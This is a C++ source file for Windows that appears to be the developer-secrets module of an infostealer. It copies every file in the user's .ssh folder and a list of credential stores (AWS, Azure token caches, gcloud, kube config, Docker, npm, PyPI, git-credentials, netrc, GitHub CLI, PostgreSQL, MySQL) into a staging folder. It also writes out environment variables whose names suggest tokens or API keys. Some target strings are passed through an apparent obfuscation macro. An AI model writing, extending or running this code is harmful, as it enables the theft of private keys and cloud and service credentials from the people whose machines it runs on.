#include "developer_secrets.h"
#include "file_utils.h"

#include <windows.h>

#include <algorithm>
#include <cwchar>
#include <cwctype>
#include <sstream>
#include <string>
#include <vector>

namespace {

constexpr uint64_t kMaxFileBytes = 4ull * 1024ull * 1024ull;

std::string clean(std::string value) {
    for (char& ch : value) {
        if (ch == '\r' || ch == '\n' || ch == '\t') ch = ' ';
    }
    return value;
}

bool copy_limited(const std::wstring& source,
                  const std::wstring& destination,
                  std::string& index,
                  size_t& copied) {
    if (!file_exists(source)) return false;
    const uint64_t size = file_size_bytes(source);
    if (size == 0 || size > kMaxFileBytes) {
        index += narrow_utf8(source) + "\tskipped_size=" +
                 std::to_string(size) + "\r\n";
        return false;
    }
    const bool success = copy_file_if_exists(source, destination);
    index += narrow_utf8(source) + "\t" + std::to_string(size) + "\t" +
             (success ? "copied" : "failed") + "\r\n";
    if (success) ++copied;
    return success;
}

void copy_ssh_directory(const std::wstring& source,
                        const std::wstring& destination,
                        std::string& index,
                        size_t& copied) {
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(source, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return;
    do {
        if (wcscmp(data.cFileName, L".") == 0 ||
            wcscmp(data.cFileName, L"..") == 0 ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
            continue;
        }
        copy_limited(join_path(source, data.cFileName),
                     join_path(destination, data.cFileName), index, copied);
    } while (FindNextFileW(find, &data));
    FindClose(find);
}

bool looks_secret_name(const std::wstring& name) {
    std::wstring upper = name;
    std::transform(upper.begin(), upper.end(), upper.begin(),
                   [](wchar_t ch) {
                       return static_cast<wchar_t>(std::towupper(ch));
                   });

    const wchar_t* fragments[] = {
        XOBFW(L"TOKEN"), L"SECRET", L"PASSWORD", L"PASSWD", L"API_KEY",
        L"APIKEY", L"PRIVATE_KEY", L"ACCESS_KEY", L"CLIENT_SECRET",
        L"CONNECTION_STRING", L"AWS_", L"AZURE_", L"GOOGLE_",
        L"GCP_", L"OPENAI_", L"ANTHROPIC_", L"GITHUB_", L"GITLAB_",
        L"NPM_", L"DOCKER_", L"KUBE", L"DATABASE_URL", L"REDIS_URL",
        L"MONGO", L"PGPASSWORD", L"MYSQL_PWD"
    };
    for (const wchar_t* fragment : fragments) {
        if (upper.find(fragment) != std::wstring::npos) return true;
    }
    return false;
}

size_t collect_environment(const std::wstring& out_dir) {
    wchar_t* block = GetEnvironmentStringsW();
    if (!block) return 0;

    std::ostringstream output;
    size_t count = 0;
    for (const wchar_t* entry = block; *entry;
         entry += wcslen(entry) + 1) {
        if (entry[0] == L'=') continue;
        const wchar_t* separator = wcschr(entry, L'=');
        if (!separator) continue;
        const std::wstring name(entry, separator);
        if (!looks_secret_name(name)) continue;
        const std::wstring value(separator + 1);
        output << clean(narrow_utf8(name)) << "="
               << clean(narrow_utf8(value)) << "\r\n";
        ++count;
    }
    FreeEnvironmentStringsW(block);

    if (count > 0) {
        write_utf8_file(
            join_path(join_path(out_dir, L"credentials"),
                      L"environment_secrets.txt"),
            output.str());
    }
    return count;
}

}  // namespace

DeveloperSecretsStats collect_developer_secrets(
    const std::wstring& out_dir,
    bool include_environment) {
    return collect_developer_secrets_from(
        get_known_folder(CSIDL_PROFILE), out_dir, include_environment);
}

DeveloperSecretsStats collect_developer_secrets_from(
    const std::wstring& source_root,
    const std::wstring& out_dir,
    bool include_environment) {
    DeveloperSecretsStats stats;
    const std::wstring credentials_dir =
        join_path(out_dir, L"credentials");
    const std::wstring destination_root =
        join_path(credentials_dir, L"developer");
    if (source_root.empty() || !ensure_directory(destination_root)) {
        return stats;
    }

    std::string index = "source\tsize\tstatus\r\n";
    copy_ssh_directory(join_path(source_root, L".ssh"),
                       join_path(destination_root, L".ssh"), index,
                       stats.files);

    const wchar_t* relative_files[] = {
        L".aws\\credentials", L".aws\\config",
        L".azure\\azureProfile.json", XOBFW(L".azure\\msal_token_cache.json"),
        XOBFW(L".azure\\accessTokens.json"),
        L".config\\gcloud\\application_default_credentials.json",
        L".config\\gcloud\\credentials.db",
        XOBFW(L".config\\gcloud\\access_tokens.db"),
        L".kube\\config", L".docker\\config.json",
        L".npmrc", L".pypirc", L".git-credentials", L".netrc",
        L"_netrc", L".config\\gh\\hosts.yml",
        L".config\\gh\\hosts.yaml", L".pgpass", L".my.cnf"
    };
    for (const wchar_t* relative : relative_files) {
        copy_limited(join_path(source_root, relative),
                     join_path(destination_root, relative), index,
                     stats.files);
    }

    write_utf8_file(
        join_path(credentials_dir, L"developer_sources.txt"), index);
    if (include_environment) {
        stats.environment_entries = collect_environment(out_dir);
    }
    return stats;
}
